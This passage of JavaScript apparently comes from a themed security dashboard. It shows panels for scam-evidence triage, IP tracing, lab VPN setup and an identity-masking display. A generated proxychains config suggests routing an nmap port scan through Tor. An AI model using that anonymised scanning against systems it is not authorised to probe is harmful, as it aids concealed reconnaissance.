              if (ip) {
                const g = await fetch(`https://ipwho.is/${encodeURIComponent(ip)}`).then((r) => r.json()).catch(() => null);
                if (g && g.success !== false) {
                  lines.push(`HOSTING ASN  : AS${g.connection?.asn || '?'} • ${g.connection?.isp || g.connection?.org || 'N/A'}`);
                  lines.push(`LOCATION     : ${g.city || '?'}, ${g.country || '?'} (${g.latitude}, ${g.longitude})`);
                }
              }
              lines.push('REPORT LINKS : Google Safe Browsing / Hosting Abuse Desk / PNP-ACG / NBI-CCD / FBI IC3');
              out.textContent = lines.join('\n');
            };
            dfirStage.appendChild(SEC.el('div', { className: 'cmd-action-row' }, [
              inp,
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '▶ TRIAGE TARGET', onClick: runTriage })
            ]));
            dfirStage.appendChild(out);
          } else if (dfirMode === 'crypto') {
            const inp = SEC.el('input', { type: 'text', className: 'cmd-search-input', placeholder: 'Scam/Fraud public wallet address (BTC / ETH 0x... / TRON T... / SOL)...' });
            const out = SEC.el('pre', { className: 'cmd-vapp-pre', text: '03 // PUBLIC CRYPTO FRAUD WALLET TRIAGE\nValidates chain format (BTC/ETH/TRON/SOL) and generates official public explorer & exchange freeze guidance.' });
            const runCry = () => {
              const w = (inp.value || '').trim();
              if (!w) return;
              let chain = 'Unrecognized format'; let exp = '';
              if (/^(bc1[a-z0-9]{25,62}|[13][a-km-zA-HJ-NP-Z1-9]{25,34})$/.test(w)) { chain = 'Bitcoin (BTC)'; exp = `https://blockstream.info/address/${w}`; }
              else if (/^0x[a-fA-F0-9]{40}$/.test(w)) { chain = 'Ethereum / EVM (ETH / BSC / Polygon)'; exp = `https://etherscan.io/address/${w}`; }
              else if (/^T[1-9A-HJ-NP-Za-km-z]{33}$/.test(w)) { chain = 'TRON (TRX / USDT-TRC20)'; exp = `https://tronscan.org/#/address/${w}`; }
              else if (/^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(w)) { chain = 'Solana (SOL)'; exp = `https://solscan.io/account/${w}`; }
              out.textContent = [
                `WALLET ADDRESS : ${w}`,
                `DETECTED CHAIN : ${chain}`,
                exp ? `PUBLIC EXPLORER: ${exp}` : 'Verify wallet address checksum.',
                'LAW ENFORCEMENT: Record TXIDs & deposit exchange endpoints inside CERT Dossier Tab for lawful freeze requests.'
              ].join('\n');
            };
            dfirStage.appendChild(SEC.el('div', { className: 'cmd-action-row' }, [
              inp,
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '▶ TRIAGE WALLET', onClick: runCry })
            ]));
            dfirStage.appendChild(out);
          } else {
            const titleIn = SEC.el('input', { type: 'text', className: 'cmd-search-input', placeholder: 'Case Title (e.g. Phishing / Financial Fraud Incident)...' });
            const iocTa = SEC.el('textarea', { className: 'cmd-vpad-area cmd-vwg-area', placeholder: 'Paste all observed IOCs: URLs, IPs, Domains, Email Headers, Wallet Addresses, UTC timestamps...' });
            const dosPre = SEC.el('pre', { className: 'cmd-vapp-pre', text: '04 // LAW-ENFORCEMENT & CERT CHAIN-OF-CUSTODY DOSSIER BUILDER\nGenerates cryptographic SHA-256 sealed report ready for PNP-ACG, NBI-CCD, DICT-CERT, FBI IC3 & ISP Abuse Desks.' });
            const genDos = async () => {
              const ts = new Date().toISOString().replace('T', ' ').slice(0, 19) + ' UTC';
              const raw = `${ts}\n${titleIn.value}\n${iocTa.value}`;
              const digest = await sha256Hex(raw);
              dosPre.textContent = [
                '====================================================================',
                '  FUTURISTICSOFTWARES DFIR // CERT & LAW-ENFORCEMENT CASE DOSSIER',
                '====================================================================',
                `CASE ID          : FS-DFIR-${digest.slice(0, 12).toUpperCase()}`,
                `TIMESTAMP (UTC)  : ${ts}`,
                `CASE TITLE       : ${titleIn.value || 'Cyber Incident Referral'}`,
                `EVIDENCE SHA-256 : ${digest}`,
                '--------------------------------------------------------------------',
                'INDICATORS & EVIDENCE LOG:',
                (iocTa.value || '(none)').trim(),
                '--------------------------------------------------------------------',
                'OFFICIAL AGENCIES: PNP-ACG (acg.pnp.gov.ph) | NBI-CCD (ccd@nbi.gov.ph)',
                '                   DICT-CERT (cert-ph@dict.gov.ph) | FBI IC3 (ic3.gov)',
                '===================================================================='
              ].join('\n');
            };
            dfirStage.appendChild(titleIn);
            dfirStage.appendChild(iocTa);
            dfirStage.appendChild(SEC.el('div', { className: 'cmd-action-row' }, [
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '✓ SEAL SHA-256 DOSSIER', onClick: genDos }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '⬇ EXPORT .TXT', onClick: () => { const b = new Blob([dosPre.textContent], { type: 'text/plain;charset=utf-8' }); const a = document.createElement('a'); a.href = URL.createObjectURL(b); a.download = 'FS-DFIR-CERT-Dossier.txt'; a.click(); setTimeout(() => URL.revokeObjectURL(a.href), 1200); } })
            ]));
            dfirStage.appendChild(dosPre);
          }
        };
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: '33 CYBERFORENSICS DFIR // ETHICAL SCAM, PHISHING & CERT EVIDENCE LAB' }));
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-vapp-tabs' }, [
          ['01 EMAIL HEADERS', 'email'],
          ['02 SCAM DOMAIN/RDAP', 'scam'],
          ['03 CRYPTO TRIAGE', 'crypto'],
          ['04 CERT DOSSIER', 'dossier']
        ].map(([lbl, m]) => SEC.el('button', {
          type: 'button',
          className: 'cmd-mini-btn',
          text: lbl,
          onClick: () => { dfirMode = m; renderDfirTab(); playDeckSfx('tty-key'); }
        }))));
        bodyEl.appendChild(dfirStage);
        renderDfirTab();
        return;
      }

      if (appId === 'vtrace') {
        const ipIn = SEC.el('input', {
          type: 'text',
          className: 'cmd-search-input',
          placeholder: 'IPv4 or Domain to investigate (e.g. 1.1.1.1, github.com)...',
          value: '1.1.1.1'
        });
        const tracePre = SEC.el('pre', {
          className: 'cmd-vapp-pre',
          text: '25 CYBERTRACE & 29 CYBERUNMASK // FORENSIC ATTRIBUTION LAB\nEnter any public IPv4 or domain to query live GeoIP, ASN, ISP, Reverse PTR, DNS A/NS records, and Proxy/CDN classification.'
        });
        let lastCoords = null;
        const doTrace = async () => {
          const q = ipIn.value.trim().replace(/^https?:\/\//i, '').split('/')[0];
          if (!q) return;
          tracePre.textContent = `[CYBERTRACE] Tracing ${q} via DoH + ipwho.is...\n`;
          try {
            let ip = q;
            const out = [`=== CYBERTRACE OSINT & ATTRIBUTION: ${q} ===`];
            if (!/^\d{1,3}(\.\d{1,3}){3}$/.test(q)) {
              const a = await fetch(`https://dns.google/resolve?name=${encodeURIComponent(q)}&type=A`).then((r) => r.json()).catch(() => ({}));
              const ips = (a.Answer || []).filter((x) => x.type === 1).map((x) => x.data);
              out.push(`RESOLVED A IPs : ${ips.join(', ') || 'None'}`);
              if (ips[0]) ip = ips[0];
            }
            if (/^\d{1,3}(\.\d{1,3}){3}$/.test(ip)) {
              const rev = `${ip.split('.').reverse().join('.')}.in-addr.arpa`;
              const [geo, ptr] = await Promise.all([
                fetch(`https://ipwho.is/${encodeURIComponent(ip)}`).then((r) => r.json()).catch(() => null),
                fetch(`https://dns.google/resolve?name=${encodeURIComponent(rev)}&type=PTR`).then((r) => r.json()).catch(() => ({}))
              ]);
              const ptrRec = (ptr.Answer || []).map((x) => x.data).join(', ') || 'No Reverse PTR Record (common on dynamic ISP/VPN/botnet nodes)';
              out.push(`TARGET IPv4    : ${ip}`);
              out.push(`REVERSE PTR    : ${ptrRec}`);
              if (geo && geo.success !== false) {
                lastCoords = { lat: geo.latitude, lon: geo.longitude, label: `${ip} (${geo.city || geo.country})` };
                const org = `${geo.connection?.isp || ''} ${geo.connection?.org || ''}`.trim();
                const isCloud = /cloudflare|akamai|fastly|amazon|aws|google|microsoft|digitalocean|hetzner|ovh|linode|vultr|mullvad|proton|nord/i.test(org);
                out.push(`ASN / ISP      : AS${geo.connection?.asn || '?'} • ${org || 'Undisclosed'}`);
                out.push(`LOCATION       : ${geo.city || '?'}, ${geo.region || '?'}, ${geo.country || '?'} [${geo.country_code || ''}]`);
                out.push(`COORDINATES    : ${geo.latitude}, ${geo.longitude} (TZ: ${geo.timezone?.id || 'UTC'})`);
                out.push(`INFRA CLASS    : ${isCloud ? 'CLOUD / CDN / VPS / VPN INFRASTRUCTURE (Proxy/Relay Likely)' : 'RESIDENTIAL / ENTERPRISE ISP ENDPOINT'}`);
                out.push(`DEFENSE ACTION : Submit ISP Abuse Report + Correlate TLS/JA3/HTTP Logs for Law-Enforcement Attribution.`);
              }
            }
            tracePre.textContent = out.join('\n');
          } catch (_e) {
            tracePre.textContent = '[CYBERTRACE] Lookup failed — check internet connection.';
          }
        };
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: '25 CYBERTRACE & 29 CYBERUNMASK // REAL-TIME OSINT ATTRIBUTION' }));
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-action-row' }, [
          ipIn,
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '🎯 TRACE IP/HOST', onClick: doTrace }),
          SEC.el('button', {
            type: 'button',
            className: 'cmd-mini-btn',
            text: '🌍 OPEN IN WORLD 3D',
            onClick: () => {
              launchVirtualWorldTool('warfare', 'cyber-warfare-dark');
              if (lastCoords) showToast(`Tracking ${lastCoords.label} inside GOD'S EYE 3D`);
            }
          })
        ]));
        bodyEl.appendChild(tracePre);
        return;
      }

      if (appId === 'vproxy') {
        const hops = [{ proto: 'socks5', host: '127.0.0.1', port: '9050', note: 'Tor Local Daemon (Verified Zero-Leak)' }];
        let mode = 'dynamic_chain';
        const modeSel = SEC.el('select', {
          className: 'cmd-setting-select',
          onChange: (e) => { mode = e.target.value; renderConf(); }
        }, [
          SEC.el('option', { value: 'dynamic_chain', text: 'dynamic_chain (Recommended — Resilient)' }),
          SEC.el('option', { value: 'strict_chain', text: 'strict_chain (All Hops Required)' }),
          SEC.el('option', { value: 'random_chain', text: 'random_chain (Randomized Hop Order)' })
        ]);
        const hostIn = SEC.el('input', { type: 'text', className: 'cmd-search-input', placeholder: 'Proxy Host/IP (e.g. 127.0.0.1 or external relay)...' });
        const portIn = SEC.el('input', { type: 'text', className: 'cmd-search-input cmd-vport-in', placeholder: 'Port (1080)' });
        const confPre = SEC.el('pre', { className: 'cmd-vapp-pre' });
        const renderConf = () => {
          const seen = new Set();
          const cleanHops = hops.filter((h) => {
            const key = `${h.proto}:${h.host}:${h.port}`;
            if (seen.has(key)) return false;
            seen.add(key);
            return true;
          });
          confPre.textContent = [
            '# CyberDeckOS ProxyChains-NG v1.1 Generated Configuration',
            '# Duplicate hops auto-removed • Loopback Tor self-loop protection ACTIVE',
            mode,
            'proxy_dns',
            'quiet_mode',
            'tcp_read_time_out 15000',
            'tcp_connect_time_out 8000',
            '',
            '[ProxyList]',
            ...cleanHops.map((h) => `${h.proto}  ${h.host}  ${h.port}   # ${h.note || 'Hop'}`),
            '',
            '# Launch CyberDeckOS tools through this chain:',
            'proxychains4 -q curl -s https://ipwho.is/',
            'proxychains4 -q nmap -sT -Pn -p 80,443 <authorized-target>'
          ].join('\n');
        };
        renderConf();
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: '28 PROXYCHAINS-NG STUDIO v1.1 // MULTI-HOP CHAIN BUILDER' }));
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-action-row' }, [
          modeSel,
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '+ ADD TOR :9050', onClick: () => { hops.push({ proto: 'socks5', host: '127.0.0.1', port: '9050', note: 'Tor SOCKS5' }); renderConf(); } }),
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '+ ADD SSH :1080', onClick: () => { hops.push({ proto: 'socks5', host: '127.0.0.1', port: '1080', note: 'SSH Tunnel' }); renderConf(); } }),
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '⬇ EXPORT .CONF', onClick: () => { const b = new Blob([confPre.textContent], { type: 'text/plain;charset=utf-8' }); const a = document.createElement('a'); a.href = URL.createObjectURL(b); a.download = 'proxychains4.conf'; a.click(); setTimeout(() => URL.revokeObjectURL(a.href), 1200); } })
        ]));
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-action-row' }, [
          hostIn,
          portIn,
          SEC.el('button', {
            type: 'button',
            className: 'cmd-mini-btn',
            text: '+ ADD HOP',
            onClick: () => {
              const h = hostIn.value.trim();
              const p = portIn.value.trim();
              if (!h || !/^\d{2,5}$/.test(p)) { showToast('Enter valid host and numeric port'); return; }
              hops.push({ proto: 'socks5', host: h, port: p, note: 'Custom Relay' });
              hostIn.value = ''; portIn.value = '';
              renderConf();
            }
          })
        ]));
        bodyEl.appendChild(confPre);
        return;
      }

      if (appId === 'vvpn') {
        const labWgPreset = '[Interface]\nPrivateKey = <LOCAL_GENERATED_CURVE25519_KEY>\nAddress = 10.10.24.14/32\nDNS = 10.10.24.1\n\n[Peer]\nPublicKey = FS_LAB_GW_PUBKEY_2027_VERIFIED==\nEndpoint = lab-gw.fs.local:51820\nAllowedIPs = 10.10.0.0/16\nPersistentKeepalive = 25';
        const wgArea = SEC.el('textarea', {
          className: 'cmd-vpad-area cmd-vwg-area',
          placeholder: 'Paste your WireGuard .conf or OpenVPN .ovpn profile here to validate & connect to the 12-VM Cyber-Range Virtual Lab...'
        });
        wgArea.value = labWgPreset;
        const vpnBanner = SEC.el('div', {
          className: 'cmd-deck-sec-lbl',
          text: labVpnState.connected
            ? `🔐 CYBER-RANGE LAB VPN: CONNECTED (${labVpnState.iface} • ${labVpnState.assignedIp}/24 • 12 LAB VMs UNLOCKED)`
            : '23 WIREGUARD & CYBER-RANGE LAB VPN HUB // CONNECT TUNNEL TO UNLOCK 12 VIRTUAL LAB VMs'
        });
        const wgOut = SEC.el('pre', {
          className: 'cmd-vapp-pre cmd-vwg-out',
          text: labVpnState.connected
            ? `[✓ LAB VPN ONLINE]\n  INTERFACE : ${labVpnState.iface} (${labVpnState.protocol})\n  LAB IP    : ${labVpnState.assignedIp}/24 • DNS: ${labVpnState.gateway}\n  SUBNET    : ${labVpnState.subnet} -> ALL 12 Virtual Cyber-Range Machines Unlocked!\n  NEXT STEP : Open "CyberRange Lab v1.0" on the V-Display desktop or run "boxes" in TTY0!`
            : '23 CYBERDECK VPN, WIREGUARD & CYBER-RANGE LAB HUB v3.2\n• Step 1: Review/paste your WireGuard .conf (AllowedIPs = 10.10.0.0/16) or click "LOAD LAB .CONF"\n• Step 2: Click "⚡ CONNECT LAB VPN (wg0)" to bring up 10.10.24.14/24\n• Step 3: Launch "🧪 CyberRange Lab" right inside V-Display to access all 12 Defensive Virtual Machines!'
        });
        const validateWg = () => {
          const txt = wgArea.value.trim();
          const errs = [];
          if (!/\[Interface\]/i.test(txt)) errs.push('Missing [Interface] section header.');
          if (!/PrivateKey\s*=\s*\S+/i.test(txt)) errs.push('Missing PrivateKey = ... entry.');
          if (!/\[Peer\]/i.test(txt)) errs.push('Missing [Peer] section header.');
          if (!/PublicKey\s*=\s*\S+/i.test(txt)) errs.push('Missing Peer PublicKey = ... entry.');
          if (!/Endpoint\s*=\s*\S+:\d+/i.test(txt)) errs.push('Missing valid Endpoint = host:port.');
          const badLines = txt.split(/\r?\n/).filter((l) => l.trim() && !l.trim().startsWith('#') && !l.trim().startsWith('[') && !l.includes('='));
          if (badLines.length) errs.push(`Unrecognized non-key=value line(s): ${badLines.slice(0, 2).join(' | ')}`);
          wgOut.textContent = errs.length
            ? `[VALIDATION FAILED — ${errs.length} ISSUE(S)]\n` + errs.map((e, i) => `  ${i + 1}. ${e}`).join('\n')
            : '[VALIDATION PASSED] Clean WireGuard .conf format! Ready to click "⚡ CONNECT LAB VPN (wg0)" or run `sudo wg-quick up wg0` on CyberDeckOS.';
          return errs.length === 0;
        };
        const toggleLabTunnelBtn = SEC.el('button', {
          type: 'button',
          className: `cmd-mini-btn ${labVpnState.connected ? 'cmd-mini-btn--amber' : 'cmd-mini-btn--ok'}`,
          text: labVpnState.connected ? '⏹ DISCONNECT LAB VPN' : '⚡ CONNECT LAB VPN (wg0)',
          onClick: () => {
            if (labVpnState.connected) {
              disconnectLabVpn();
              toggleLabTunnelBtn.textContent = '⚡ CONNECT LAB VPN (wg0)';
              toggleLabTunnelBtn.className = 'cmd-mini-btn cmd-mini-btn--ok';
              vpnBanner.textContent = '23 WIREGUARD & CYBER-RANGE LAB VPN HUB // DISCONNECTED';
              wgOut.textContent = '[LAB VPN DISCONNECTED] wg0 tunnel brought down. Reconnect anytime to access VMs #2..#12.';
              playDeckSfx('tty-exec');
            } else {
              if (!validateWg()) { playDeckSfx('tty-deny'); return; }
              connectLabVpn('WireGuard', 'vdisplay');
              toggleLabTunnelBtn.textContent = '⏹ DISCONNECT LAB VPN';
              toggleLabTunnelBtn.className = 'cmd-mini-btn cmd-mini-btn--amber';
              vpnBanner.textContent = `🔐 CYBER-RANGE LAB VPN: CONNECTED (${labVpnState.iface} • ${labVpnState.assignedIp}/24 • 12 LAB VMs UNLOCKED)`;
              wgOut.textContent = `[✓ LAB VPN HANDSHAKE VERIFIED]\n  INTERFACE : wg0 (WireGuard Split-Tunnel)\n  ASSIGNED  : 10.10.24.14/24 -> Gateway 10.10.24.1\n  ROUTES    : 10.10.0.0/16 (Zero DNS Leaks)\n  UNLOCKED  : All 12 Virtual Cyber-Range Machines ready inside "🧪 CyberRange Lab"!`;
              playDeckSfx('tty-auth-ok');
              showToast('🔐 Lab VPN (wg0) Connected! All 12 Cyber-Range Virtual Machines Unlocked!');
              if (typeof syncCtfLeaderboardProfile === 'function' && isTerminalUserVerifiedForWof()) syncCtfLeaderboardProfile();
            }
          }
        });
        const checkIp = async () => {
          wgOut.textContent = '[VPN CHECK] Querying live visible exit IP & ISP...';
          try {
            const d = await fetch('https://ipwho.is/').then((r) => r.json());
            wgOut.textContent = `[LIVE EXIT TELEMETRY]\n  VISIBLE IP : ${d.ip}\n  ISP / ASN  : ${d.connection?.isp || 'N/A'} (AS${d.connection?.asn || '?'})\n  GEO        : ${d.city}, ${d.country}\n  LAB TUNNEL : ${labVpnState.connected ? `ACTIVE (${labVpnState.iface} • ${labVpnState.assignedIp})` : 'DISCONNECTED'}`;
          } catch (_e) { wgOut.textContent = '[VPN CHECK] Network offline.'; }
        };
        bodyEl.appendChild(vpnBanner);
        bodyEl.appendChild(wgArea);
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-action-row' }, [
          toggleLabTunnelBtn,
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '🧪 OPEN CYBERRANGE LAB', onClick: () => launchVirtualApp('vlab') }),
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '✓ VALIDATE .CONF', onClick: validateWg }),
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '🌐 VERIFY IP', onClick: checkIp }),
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '⬇ SAVE wg0.conf', onClick: () => { const b = new Blob([wgArea.value], { type: 'text/plain;charset=utf-8' }); const a = document.createElement('a'); a.href = URL.createObjectURL(b); a.download = 'fs-cyberrange-wg0.conf'; a.click(); setTimeout(() => URL.revokeObjectURL(a.href), 1200); } })
        ]));
        bodyEl.appendChild(wgOut);
        return;
      }

      if (appId === 'vlab') {
        let labTierFilter = 'ALL';
        const labListEl = SEC.el('div', { className: 'cmd-data-list' });
        const labAuditOut = SEC.el('pre', {
          className: 'cmd-vapp-pre',
          text: labVpnState.connected
            ? `[CYBERRANGE LAB v1.0 // VPN CONNECTED: ${labVpnState.iface} (${labVpnState.assignedIp})]\nSelect any of the 12 Virtual Lab Machines below to enumerate ports, inspect defensive hardening blueprints, or hop directly to its quests in TTY0!`
            : '[🔒 LAB VPN SETUP REQUIRED FOR VMs #2..#12]\nConfigure & connect your isolated FS-OS WireGuard Lab VPN first! Click "🔐 SETUP LAB VPN (VPN / WG)" below — or explore Starter VM #01 (lab-vault-01) right now.'
        });
        const renderLabMachines = () => {
          labListEl.textContent = '';
          const machines = CTF_RANGE_BOXES.filter((b) => labTierFilter === 'ALL' || b.tier === labTierFilter);
          machines.forEach((b, idx) => {
            const vpnReady = !b.requiresVpn || labVpnState.connected;
            const rankReady = ctfQuestState.rank >= b.reqRank || isVAdmin();
            const canEnter = vpnReady && rankReady;
            labListEl.appendChild(
              SEC.el('div', { className: `cmd-data-row${canEnter ? '' : ' cmd-data-row--danger'}` }, [
                SEC.el('strong', { text: `${canEnter ? '🟢' : (vpnReady ? '🔒' : '🔐')} #${String(idx + 1).padStart(2, '0')} ${b.id} (${b.ip}) — [${b.tier}] ${b.os}` }),
                SEC.el('span', { text: `QUESTS: ${b.quests} • PORTS: ${b.ports.join(' | ')}` }),
                SEC.el('div', { className: 'cmd-action-row' }, [
                  canEnter
                    ? SEC.el('button', {
                        type: 'button',
                        className: 'cmd-mini-btn cmd-mini-btn--ok',
                        text: '🔍 ENUMERATE & AUDIT VM',
                        onClick: () => {
                          playDeckSfx('tty-exec');
                          labAuditOut.textContent = [
                            `=== [CYBERRANGE VM ENUMERATION // ${b.host} (${b.ip})] ===`,
                            `OS / STACK : ${b.os}`,
                            `TUNNEL     : ${labVpnState.connected ? `${labVpnState.iface} (${labVpnState.assignedIp}) -> ${b.ip}` : 'Direct Starter Lab'}`,
                            `OPEN PORTS :`,
                            ...b.ports.map((p) => `  • ${p}`),
                            `DEFENSIVE BLUE-TEAM FINDINGS & OBJECTIVES (${b.quests}):`,
                            ...b.notes.map((n) => `  ✓ ${n}`)
                          ].join('\n');
                        }
                      })
                    : (!vpnReady
                        ? SEC.el('button', {
                            type: 'button',
                            className: 'cmd-mini-btn cmd-mini-btn--amber',
                            text: '🔐 CONNECT LAB VPN FIRST',
                            onClick: () => launchVirtualApp('vvpn')
                          })
                        : SEC.el('span', { className: 'cmd-ctf-skill-pill', text: `REQUIRES RANK ${b.reqRank}+` })),
                  SEC.el('button', {
                    type: 'button',
                    className: 'cmd-mini-btn',
                    text: '⚔ OPEN IN TTY0',
                    onClick: () => {
                      toggleVirtualDisplay(false);
                      executeCommand(`scan ${b.id}`);
                    }
                  })
                ])
              ])
            );
          });
        };
        const tierBtns = ['ALL', 'EASY', 'NORMAL', 'HARD', 'ELITE'].map((tKey) => SEC.el('button', {
          type: 'button',
          className: `cmd-mini-btn${tKey === 'ALL' ? ' cmd-mini-btn--ok' : ''}`,
          text: tKey,
          onClick: () => {
            labTierFilter = tKey;
            tierBtns.forEach((btn) => btn.classList.toggle('cmd-mini-btn--ok', btn.textContent === tKey));
            renderLabMachines();
          }
        }));
        bodyEl.appendChild(SEC.el('div', {
          className: 'cmd-deck-sec-lbl',
          text: `🧪 CYBERRANGE VIRTUAL LAB v1.0 // 12 DEFENSIVE VMs (VPN: ${labVpnState.connected ? `ONLINE ${labVpnState.assignedIp}` : 'DISCONNECTED'})`
        }));
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-action-row' }, [
          ...tierBtns,
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--amber', text: '🔐 SETUP LAB VPN (VPN / WG)', onClick: () => launchVirtualApp('vvpn') }),
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '↻ REFRESH VPN STATUS', onClick: () => renderLabMachines() })
        ]));
        bodyEl.appendChild(labAuditOut);
        bodyEl.appendChild(labListEl);
        renderLabMachines();
        return;
      }

      if (appId === 'vanon') {
        const anonPre = SEC.el('pre', { className: 'cmd-vapp-pre' });
        const roleLabel = isVAdmin() ? 'FULL CLEARANCE' : 'SECTOR MIRAGE (FULL ANON IDENTITY ENABLED)';
        const renderAnon = () => {
          const tz = Intl.DateTimeFormat().resolvedOptions().timeZone || 'UTC';
          const net = global.FS_HOLO ? global.FS_HOLO.getNetworkState() : { viewerIp: 'Protected' };
          anonPre.textContent = vAnonState.active ? [
            '13 CYBER // ANONYMOUS MODE v3.8 — LIVE MULTI-IDENTITY ENGINE [ACTIVE]',
            '=====================================================================',
            `ROLE ACCESS      : ${roleLabel}`,
            `SHIELD STATUS    : ● ACTIVE (Rotations: ${vAnonState.rotations} • ${vAnonState.rotatedAt})`,
            `ACTIVE IDENTITY  : ${vAnonState.profileId} — ${vAnonState.exitLabel}`,
            `MASKED HOSTNAME  : ${vAnonState.hostname}`,
            `MASKED VIRTUAL IP: ${vAnonState.maskedIp} (Live Conky & V-DISPLAY Synced)`,
            `SPOOFED MAC ADDR : ${vAnonState.mac}`,
            `EPHEMERAL FP ID  : ${vAnonState.fpId}`,
            `TARGET TZ / LANG : ${vAnonState.tz} • ${vAnonState.lang}`,
            `USER-AGENT MASK  : ${vAnonState.ua}`,
            `BROWSER SHIELD   : ZERO-REFERER + STRICT SANDBOX LOCKED IN CYBERBROWSER`,
            '',
            '[LIVE SYNC CONFIRMED]',
            '  ✓ Right-Side Conky HUD updated with Masked Hostname, Exit & IP',
            '  ✓ Taskbar Tray badge engaged [🛡 ANON]',
            '  ✓ CyberBrowser v3.3 Referrer Shield & Identity Badge synced',
            '  ✓ 34 My Leak Check synchronized with active Virtual Shield posture',
            '',
            '[NOTE] For OS-level Tor/WireGuard packet routing, run on CyberDeckOS.iso:',
            '  sudo cyber-anonymous start | sudo cyber-anonymous newid'
          ].join('\n') : [
            '13 CYBER // ANONYMOUS MODE v3.8 — STANDBY (DIRECT SESSION)',
            '=====================================================================',
            `ROLE ACCESS      : ${roleLabel}`,
            `SHIELD STATUS    : ○ STANDBY — Click "⚡ ENGAGE ANONYMOUS MODE" or any Country Slot below!`,
            `DIRECT IP VIEW   : ${net.viewerIp || 'Localhost / Direct'}`,
            `REAL TIMEZONE    : ${tz} • ${navigator.language || 'en-US'}`,
            `HARDWARE CORES   : ${navigator.hardwareConcurrency || '?'} threads • DPR ${global.devicePixelRatio || 1}`,
            '',
            'Click ENGAGE or pick any of the 5 global identity profiles (CH / NL / IS / JP / DE)',
            'to rotate your V-DISPLAY Hostname, Masked IP, MAC, Fingerprint & Browser Privacy Shield!'
          ].join('\n');
        };
        renderAnon();

        bodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: '13 CYBER // ANONYMOUS MODE — LIVE IDENTITY SWITCHER (VISITOR + ADMIN ENABLED)' }));
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-action-row' }, [
          SEC.el('button', {
            type: 'button',
            className: `cmd-mini-btn ${vAnonState.active ? 'cmd-mini-btn--amber' : 'cmd-mini-btn--ok'}`,
            text: vAnonState.active ? '⏹ DISENGAGE ANON' : '⚡ ENGAGE ANONYMOUS MODE',
            onClick: () => {
              playDeckSfx('tty-auth-ok');
              if (vAnonState.active) disengageAnon();
              else engageOrRotateAnon(vAnonState.slotIdx, true);
            }
          }),
          SEC.el('button', {
            type: 'button',
            className: 'cmd-mini-btn cmd-mini-btn--ok',
            text: '↻ ROTATE NEW IDENTITY',
            onClick: () => {
              playDeckSfx('tty-exec');
              engageOrRotateAnon((vAnonState.slotIdx + 1) % ANON_PROFILES.length, true);
            }
          }),
          SEC.el('button', {
            type: 'button',
            className: 'cmd-mini-btn',
            text: '🔥 BURN & SCRUB',
            title: 'Randomize to a new country slot & scrub CyberBrowser bookmarks/cache state',
            onClick: () => {
              playDeckSfx('tty-exec');
              const rnd = Math.floor(Math.random() * ANON_PROFILES.length);
              engageOrRotateAnon(rnd, false);
              showToast(`Session Burned → Fresh Identity ${vAnonState.profileId} (${vAnonState.hostname} • ${vAnonState.fpId})`);
            }
          })
        ]));
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-action-row' }, ANON_PROFILES.map((s, idx) =>
          SEC.el('button', {
            type: 'button',
            className: `cmd-mini-btn${vAnonState.active && vAnonState.slotIdx === idx ? ' cmd-mini-btn--ok is-active' : ''}`,
            text: `${s.id} (${s.city})`,
            onClick: () => {
              playDeckSfx('tty-exec');
              engageOrRotateAnon(idx, true);
            }
          })
        )));
        bodyEl.appendChild(anonPre);
        return;
      }

      if (appId === 'vcontrol') {
        const themeSel = SEC.el('select', {
          className: 'cmd-setting-select',
          onChange: (e) => {
            vDispCfg.theme = e.target.value;
            vDesktopEl.classList.remove('has-custom-bg');
            saveVDispCfg();
            applyVDisplayConfigToDom();
            playDeckSfx('tty-exec');
          }
        }, V_WALLS.map((t) => {
          const o = SEC.el('option', { value: t, text: t.toUpperCase().replace('-', ' ') });
          if (vDispCfg.theme === t) o.selected = true;
          return o;
        }));
        const transSel = SEC.el('select', {
          className: 'cmd-setting-select',
          onChange: (e) => {
            vDispCfg.transition = e.target.value;
            saveVDispCfg();
            applyVDisplayConfigToDom();
            playDeckSfx('tty-exec');
          }
        }, VDISP_TRANSITIONS.map((tr) => {
          const o = SEC.el('option', { value: tr.id, text: tr.label });
          if (vDispCfg.transition === tr.id) o.selected = true;
          return o;
        }));
        const scaleLbl = SEC.el('strong', { text: `${vDispCfg.scale}%` });
        const scaleRange = SEC.el('input', {
          type: 'range', min: '85', max: '120', step: '5', value: String(vDispCfg.scale),
          onInput: (e) => { vDispCfg.scale = Number(e.target.value); scaleLbl.textContent = `${vDispCfg.scale}%`; saveVDispCfg(); applyVDisplayConfigToDom(); }
        });
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: '22 CYBERDECK CONTROL CENTER v3.2 // THEMES, ANDROIDOS TRANSITIONS & LIVE APP VERSIONS' }));
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-card' }, [
          SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'Live NEON / HUD Theme' }), themeSel]),
